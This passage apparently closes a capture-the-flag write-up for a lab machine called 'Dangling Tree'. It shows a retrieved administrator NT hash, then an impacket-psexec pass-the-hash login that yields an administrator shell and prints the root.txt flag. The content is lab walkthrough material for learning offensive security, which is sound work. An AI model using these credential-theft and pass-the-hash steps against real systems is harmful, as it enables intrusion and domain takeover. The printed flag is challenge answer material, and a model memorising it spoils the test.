[*]     SAN URL SID: 'S-1-5-21-4220238332-57023728-1129110646-500'
[*]     Security Extension SID: 'S-1-5-21-4220238332-57023728-1129110646-500'
[*] Using principal: 'administrator@danglingtree.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@danglingtree.htb': aad3b435b51404eeaad3b435b51404ee:8cacb3a97e460c65d105ca7cd9913925
```
we can grab root.txt from administrator shell by `psexec` shell
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:8cacb3a97e460c65d105ca7cd9913925 administrator@10.129.220.117
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Requesting shares on 10.129.220.117.....
[*] Found writable share ADMIN$
[*] Uploading file PiTGzSKS.exe
[*] Opening SVCManager on 10.129.220.117.....
[*] Creating service jnAa on 10.129.220.117.....
[*] Starting service jnAa.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.26100.33158]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\System32> cd C:\USERS\ADMINISTRATOR
 
C:\Users\Administrator> cd Desktop
 
dC:\Users\Administrator\Desktop> ir
 Volume in drive C has no label.
 Volume Serial Number is 343F-A409

 Directory of C:\Users\Administrator\Desktop

06/08/2026  09:27 AM    <DIR>          .
t03/25/2026  09:19 PM    <DIR>          ..
11/27/2026  04:55 PM                34 root.txt
               1 File(s)             34 bytes
               2 Dir(s)   9,034,407,936 bytes free

C:\Users\Administrator\Desktop>type root.txt
a0c7f45c7cfc6a457ca8546f27d33306
```

![Dangling Tree screenshot 22](../../assets/images/dangling-tree-22.png)